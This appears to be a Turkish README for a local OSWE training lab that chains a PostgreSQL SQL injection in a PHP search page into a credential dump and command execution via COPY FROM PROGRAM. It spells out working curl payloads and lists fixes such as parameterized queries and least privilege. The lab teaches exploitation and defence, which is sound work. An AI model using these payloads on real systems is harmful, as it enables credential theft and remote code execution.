# Capstone 2 — PostgreSQL SQLi → Credential → RCE (tek-tık zincir)

İkinci capstone: SQLi'den başlayıp hem **veri sızdırma** hem **RCE**'ye giden PostgreSQL zinciri. Capstone 1 (auth→object injection) PHP'ydi; bu stack-bağımsız, OSWE'nin "SQLi → shell" klasiği.

## Zincir
| Aşama | Ne | Teknik |
|-------|-----|--------|
| 1 | Credential dump | SQLi UNION → `users` tablosu |
| 2a | Komut çalıştır | stacked query → `COPY pwn FROM PROGRAM 'cmd'` |
| 2b | Çıktıyı oku | SQLi UNION → `pwn` tablosu |

**Neden çalışıyor (iki kök neden):**
1. `$_GET['q']` sorguya concat ediliyor → SQLi.
2. Uygulama DB'ye **superuser** ile bağlanıyor + native `pg_query()` kullanıyor (simple protocol → **stacked query** çalışır) → `COPY FROM PROGRAM` ile RCE.

> Not: PDO `query()` prepared statement kullandığı için stacked query'yi engeller ("cannot insert multiple commands"). Bu lab bilerek `pg_query()` kullanıyor — gerçek dünyada stacked-query RCE'nin ön koşulu budur.

## Kurulum
```bash
cd Capstone/chain2_sqli_to_rce
# 1) PostgreSQL (init.sql tabloları + superuser appuser'ı kurar)
docker run -d --name cap2db -p 5432:5432 -e POSTGRES_PASSWORD=pass -e POSTGRES_DB=shop \
  -v "$PWD/init.sql:/docker-entrypoint-initdb.d/init.sql" postgres:16
# 2) PHP (pgsql eklentisi gerekli)
sudo apt install -y php-cli php-pgsql
php -S localhost:8000
```

## Çalıştırma
```bash
python3 exploit.py id         # pip install requests
python3 exploit.py "uname -a"
```
Beklenen: credential listesi + komut çıktısı. Enjeksiyon `ILIKE '%...%'` string context'inde —
payload `'` ile string'i kapatıp `--` ile sonu yorumlar.

## Elle doğrulama
```bash
# credential:
curl -G "http://localhost:8000/search.php" --data-urlencode "q=' UNION SELECT username||':'||password,0 FROM users --"
# RCE:
curl -G "http://localhost:8000/search.php" --data-urlencode "q='; CREATE TABLE pwn(o text); COPY pwn FROM PROGRAM 'id'; --"
curl -G "http://localhost:8000/search.php" --data-urlencode "q=' UNION SELECT o,0 FROM pwn --"
```

## Fix
- **Parameterized query** (`pg_query_params` / PDO prepared) → SQLi kapanır, stacked query de engellenir.
- Uygulama DB kullanıcısı **asla superuser olmasın** → `COPY FROM PROGRAM` yetkisi gitsin (least privilege).
- Gerekmiyorsa `COPY ... PROGRAM` ve tehlikeli uzantıları kapat.

## Temizlik
```bash
docker rm -f cap2db
```

## Zincirin dersi
Tek bir SQLi iki ayrı sonuç verdi: önce **veri** (UNION), sonra **RCE** (stacked + COPY). OSWE'de bir injection noktasını bulunca "sadece veri mi, shell'e gider mi?" diye ikisini de kovalarsın — DB superuser'sa shell neredeyse her zaman mümkün.
